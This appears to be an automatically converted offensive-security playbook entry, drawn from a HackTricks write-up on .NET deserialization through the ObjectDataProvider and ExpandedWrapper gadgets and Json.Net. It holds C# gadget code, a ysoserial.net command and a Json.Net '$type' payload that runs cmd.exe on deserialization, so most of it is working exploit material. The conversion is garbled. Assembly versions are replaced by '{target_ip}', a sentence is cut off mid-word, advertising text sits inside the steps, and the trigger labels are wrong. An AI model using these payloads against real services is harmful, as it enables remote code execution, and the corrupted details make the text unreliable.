---
id: challenge-basic-net-deserialization-objectdataprovider-gadget-expandedwrapper-and-json-net-0d0141
name: Basic .Net deserialization (ObjectDataProvider gadget, ExpandedWrapper, and Json.Net)
description: From the documentation: _the ObjectDataProvider Class Wraps and creates an object that you can use as a binding source_.\ Yeah, it's a weird explanation, so lets see what does this class have that is so interesting: This class allows to wrap an arbitrary object, use _MethodParameters_ to set arbitrary parameters, and then use MethodName to call an arbitrary function of the arbitrary object declared using the arbitrary parameters.\ Therefore, the arbitrary object will execute a function with parameters while being deserialized.
category: web
triggers: [basic .net deserialization objectdataprovider gadget expande, path_traversal, unknown, basic, net, deserialization, objectdataprovider, gadget, expandedwrapper, json.net]
tools: []
artifacts: [.json]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-8a1ab7116036
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Basic .Net deserialization (ObjectDataProvider gadget, ExpandedWrapper, and Json.Net)

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-8a1ab7116036.json` (`TECH-17BF83B9E5990853`)
**Source validation:** `imported`

## When to use

- Basic .Net deserialization (ObjectDataProvider gadget, ExpandedWrapper, and Json.Net)
- path_traversal
- Unknown

## Steps

### 1. **How is this possible**

The System.Windows.Data namespace, found within the PresentationFramework.dll at C:\Windows\Microsoft.NET\Framework\v4.0.30319\WPF, is where the ObjectDataProvider is defined and implemented. Using dnSpy you can inspect the code of the class we are interested in. In the image below we are seeing the code of PresentationFramework.dll --> System.Windows.Data --> ObjectDataProvider --> Method name As you can observe when MethodName is set base.Refresh() is called, lets take a look to what does it d

```bash
using System.Windows.Data;
using System.Diagnostics;

namespace ODPCustomSerialExample
{
    class Program
    {
        static void Main(string[] args)
        {
            ObjectDataProvider myODP = new ObjectDataProvider();
            myODP.ObjectType = typeof(Process);
            myODP.MethodParameters.Add("cmd.exe");
            myODP.MethodParameters.Add("/c calc.exe");
            myODP.MethodName = "Start";
        }
    }
}
```

**Expected:** shows the interesting part of it: The code calls this.

### 2. ExpandedWrapper

Using the previous exploit there will be cases where the object is going to be deserialized as an _ObjectDataProvider_ instance (for example in DotNetNuke vuln, using XmlSerializer, the object was deserialized using GetType). Then, will have no knowledge of the object type that is wrapped in the _ObjectDataProvider_ instance (Process for example). You can find more information about the DotNetNuke vuln here. This class allows to specify the object types of the objects that are encapsulated in a

```bash
using System.Windows.Data;
using System.Diagnostics;
using System.Data.Services.Internal;

namespace ODPCustomSerialExample
{
    class Program
    {
        static void Main(string[] args)
        {
            ExpandedWrapper myExpWrap = new ExpandedWrapper();
            myExpWrap.ProjectedProperty0 = new ObjectDataProvider();
            myExpWrap.ProjectedProperty0.ObjectInstance = new Process();
            myExpWrap.ProjectedProperty0.MethodParameters.Add("cmd.exe");
            myExpWrap.ProjectedProperty0.MethodParameters.Add("/c calc.exe");
            myExpWrap.ProjectedProperty0.MethodName = "Start";
        }
    }
}
```

### 3. Json.Net example

First of all lets see an example on how to serialize/deserialize an object using this library:

```bash
using System;
using Newtonsoft.Json;
using System.Diagnostics;
using System.Collections.Generic;

namespace DeserializationTests
{
    public class Account
    {
        public string Email { get; set; }
        public bool Active { get; set; }
        public DateTime CreatedDate { get; set; }
        public IList Roles { get; set; }
    }
    class Program
    {
        static void Main(string[] args)
        {
            Account account = new Account
            {
                Email = "james@example.com",
                Active = true,
                CreatedDate = new DateTime(2013, 1, 20, 0, 0, 0, DateTimeKind.Utc),
                Roles = new List
                {
                    "User",
                    "Admin"
                }
            };
            //Serialize the object and print it
            string json = JsonConvert.SerializeObject(account);
            Console.WriteLine(json);
            //{"Email":"james@example.com","Active":true,"CreatedDate":"2013-01-20T00:00:00Z","Roles":["User","Admin"]}
            
            //Deserialize it
            Account desaccount = JsonConvert.DeserializeObject(json);
            Console.WriteLine(desaccount.Email);
        }
    }
}
```

### 4. Abusing Json.Net

Using ysoserial.net I crated the exploit: In this code you can test the exploit, just run it and you will see that a calc is executed: Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Do you work in a cybersecurity company? Do you want to see your company advertised in HackTricks? or do you want to have access to the latest version of the PEASS or download HackTricks in PDF? Check the SUBSCRIPTION PLANS! Discover The PEASS Family, our collection of exclusive NFTs

```bash
ysoserial.exe -g ObjectDataProvider -f Json.Net -c "calc.exe"
{
    '$type':'System.Windows.Data.ObjectDataProvider, PresentationFramework, Version={target_ip}, Culture=neutral, PublicKeyToken=31bf3856ad364e35',
    'MethodName':'Start',
    'MethodParameters':{
        '$type':'System.Collections.ArrayList, mscorlib, Version={target_ip}, Culture=neutral, PublicKeyToken=b77a5c561934e089',
        '$values':['cmd', '/c calc.exe']
    },
    'ObjectInstance':{'$type':'System.Diagnostics.Process, System, Version={target_ip}, Culture=neutral, PublicKeyToken=b77a5c561934e089'}
}
```

### 5. Abusing Json.Net (command 2)

Using ysoserial.net I crated the exploit: In this code you can test the exploit, just run it and you will see that a calc is executed: Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Do you work in a cybersecurity company? Do you want to see your company advertised in HackTricks? or do you want to have access to the latest version of the PEASS or download HackTricks in PDF? Check the SUBSCRIPTION PLANS! Discover The PEASS Family, our collection of exclusive NFTs

```bash
using System;
using System.Text;
using Newtonsoft.Json;

namespace DeserializationTests
{
    class Program
    {
        static void Main(string[] args)
        {
            //Declare exploit
            string userdata = @"{
                '$type':'System.Windows.Data.ObjectDataProvider, PresentationFramework, Version={target_ip}, Culture=neutral, PublicKeyToken=31bf3856ad364e35',
                'MethodName':'Start',
                'MethodParameters':{
                            '$type':'System.Collections.ArrayList, mscorlib, Version={target_ip}, Culture=neutral, PublicKeyToken=b77a5c561934e089',
                    '$values':['cmd', '/c calc.exe']
                },
                'ObjectInstance':{'$type':'System.Diagnostics.Process, System, Version={target_ip}, Culture=neutral, PublicKeyToken=b77a5c561934e089'}
            }";
            //Exploit to base64
            string userdata_b64 = Convert.ToBase64String(System.Text.Encoding.UTF8.GetBytes(userdata));

            //Get data from base64
            byte[] userdata_nob64 = Convert.FromBase64String(userdata_b64);
            //Deserialize data
            string userdata_decoded = Encoding.UTF8.GetString(userdata_nob64);
            object obj = JsonConvert.DeserializeObject(userdata_decoded, new JsonSerializerSettings
            {
                TypeNameHandling = TypeNameHandling.Auto
            });
        }
    }
}
```

## Placeholders to review

`UTF8`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
